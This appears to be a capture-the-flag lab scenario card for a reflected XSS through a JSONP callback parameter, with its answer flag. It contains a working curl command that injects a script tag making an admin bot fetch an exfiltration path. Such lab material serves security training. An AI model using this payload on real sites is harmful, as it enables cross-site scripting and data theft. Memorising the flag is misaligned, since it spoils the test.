# Scenario 028 — XSS via JSONP callback parameter

**Port:** 8028 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XSS-JSONP

Reflect callback as inline script:
```
curl -d 'url=http://127.0.0.1:80/jsonp?callback=<script>fetch("/admin/exfil")</script>' http://localhost:8028/report
```

## Flag
`FLAG{7eb889ae946b19fc110329fb5649f144}`
